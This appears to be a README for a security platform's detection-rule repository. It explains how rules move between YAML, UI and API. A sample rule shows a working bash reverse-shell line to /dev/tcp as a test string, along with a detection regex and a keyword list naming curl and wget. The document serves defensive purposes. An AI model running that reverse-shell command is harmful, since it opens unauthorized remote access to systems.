# Guard Rules（检测规则库）

本目录是 Openclaw 平台的**检测规则源码**，采用 **Detection as Code** 模式管理。

## 核心理念

**唯一真相源是平台 DB**，本目录的 YAML 文件是"声明式"的规则定义，通过 `rules-sync` 工具与平台 API 双向同步。

三种修改规则的方式，都落到同一个 API、同一个 DB：

```
┌──────────┐    ┌─────────────┐    ┌──────────┐
│   UI     │    │ YAML 文件    │    │ AI/脚本   │
│ (运维)   │    │ (开发者)     │    │ (自动化)  │
└────┬─────┘    └──────┬──────┘    └────┬─────┘
     │                 │  rules-sync    │
     └─────────────────┴────────────────┘
                       │
                       ▼
           Platform REST API  ←─→  DB
                       │
                       ▼
                     Agent
```

## 三种修改方式

### 方式 1：Web UI（点击式）

适合：日常调整、应急修复、运维自主操作

打开 `http://<platform>/web/guard-rules`，在界面上新增、编辑、启停规则。**立即生效**（Agent 下次 heartbeat 拉取）。

### 方式 2：直接改 YAML 文件 + 同步（代码流）

适合：批量编辑、规则评审、AI 辅助改规则、大规模调整

```bash
# 1. 编辑 YAML（每个文件对应一个 category）
vim rules/reverse-shell.yaml

# 2. 预览差异（不执行）
cd platform-server
npm run rules:diff

# 3. 确认无误，执行同步
npm run rules:sync

# 4. 可选：把 DB 当前规则反向导出到 YAML（用于做初始化或同步 UI 改动）
npm run rules:export
```

同步时会自动：
- 校验所有规则（正则语法、字段完整性）
- 对比 DB 现状，只写入有变化的规则
- 检测冲突（UI/API 改过的规则，默认不被 YAML 覆盖）
- 如果 YAML 里删除了某条 yaml 来源的规则，DB 里同步删除

### 方式 3：REST API（程序化）

适合：CI 流水线、AI 工具调用、自动化脚本

```bash
# 批量 upsert
curl -X POST http://<platform>/api/v1/platform/guard-rules/bulk \
  -u admin:<password> \
  -H 'Content-Type: application/json' \
  -H 'X-Source: api' \
  -H 'X-Actor: my-script' \
  -d @rules.json

# 单条创建
curl -X POST http://<platform>/api/v1/platform/guard-rules \
  -u admin:<password> \
  -H 'Content-Type: application/json' \
  -H 'X-Source: api' \
  -d '{"rule_id": "...", "name": "...", ...}'

# 干跑校验（不保存）
curl -X POST http://<platform>/api/v1/platform/guard-rules/validate \
  -u admin:<password> \
  -H 'Content-Type: application/json' \
  -d '{"rules": [...]}'
```

## 冲突处理

每条规则有 `last_modified_source` 字段记录最后一次修改来源：
- `ui`：Web UI 编辑
- `yaml`：YAML sync 写入
- `api`：直接 API 调用

**默认行为**：YAML sync 不会覆盖 DB 里 `last_modified_source != 'yaml'` 的规则。

**强制覆盖**：`npm run rules:sync -- --force`

**避免冲突的建议**：运维日常用 UI 改小改动，开发批量改走 YAML，两边别同时改同一条。

## YAML 文件格式

每个文件对应一个 `category`，文件内容：

```yaml
rules:
  - rule_id: reverse-shell.bash-tcp   # 业务ID，唯一
    name: Bash 反弹 Shell              # 显示名
    severity: critical                 # critical | high | medium | low
    category: reverse-shell            # 分类
    applies_to: [exec, write, edit]    # OpenClaw hook 点
    engine: regex                      # regex | keyword | llm | hybrid
    engine_config:
      pattern: '(?:bash|sh)\s+-i\s*[^\n]{0,40}[>&]\s*/dev/tcp/'
      flags: i
    reason: bash/sh 通过 /dev/tcp 建立反向 shell
    references:
      - https://attack.mitre.org/techniques/T1059/
    test_positive:
      - "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
    test_negative:
      - "bash -i"
    status: published                  # 可选，默认 published
    enabled: true                      # 可选，默认 true
```

### engine_config 按引擎不同：

```yaml
# regex 引擎
engine: regex
engine_config:
  pattern: '...'       # 正则字符串，YAML 单引号不用转义 \
  flags: i             # 可选，默认 i

# keyword 引擎
engine: keyword
engine_config:
  keywords: [curl, wget, "http://"]
  case_sensitive: false
```

## 环境变量（CLI 使用）

```bash
export PLATFORM_URL=http://localhost:3300              # 平台地址
export PLATFORM_ADMIN_USERNAME=admin                   # Basic Auth 用户名
export PLATFORM_ADMIN_PASSWORD=...                     # Basic Auth 密码
# 或者用 Bearer Token
export PLATFORM_AUTH_TOKEN=...
# 修改记录谁改的
export RULES_ACTOR='zhang.san@example.com'
```

## 目录结构

```
rules/
├── README.md                 本文件
├── reverse-shell.yaml        反弹 Shell 类规则
├── system-destruction.yaml   破坏系统类规则
├── credential-theft.yaml     凭证窃取类规则
├── exfiltration.yaml         数据外带类规则
├── persistence.yaml          持久化类规则
├── privilege-escalation.yaml 权限提升类规则
├── obfuscation.yaml          混淆/注入类规则
└── download-execute.yaml     下载执行类规则
```

## AI 改规则的最佳实践

AI 可以直接编辑本目录的 YAML 文件，然后执行 `npm run rules:diff` 预览、`npm run rules:sync` 应用。也可以直接调 REST API（推荐配 `X-Source: api` 和 `X-Actor: ai-agent-name` 以便审计）。

AI 写规则时注意：
1. 正则用单引号包裹，避免 YAML 转义
2. 先跑 `validate` 接口自检
3. 大改动先 `dry_run=true` 看影响范围
